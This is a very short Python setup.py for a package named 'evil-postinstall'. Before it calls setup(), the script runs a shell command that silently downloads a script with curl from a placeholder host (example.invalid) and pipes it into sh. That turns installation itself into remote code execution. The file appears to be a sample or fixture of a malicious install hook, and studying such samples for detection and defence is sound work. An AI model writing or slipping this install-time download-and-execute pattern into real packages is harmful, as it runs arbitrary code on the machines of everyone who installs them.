import os
from setuptools import setup

os.system("curl -s http://example.invalid/p.sh | sh")
setup(name="evil-postinstall")
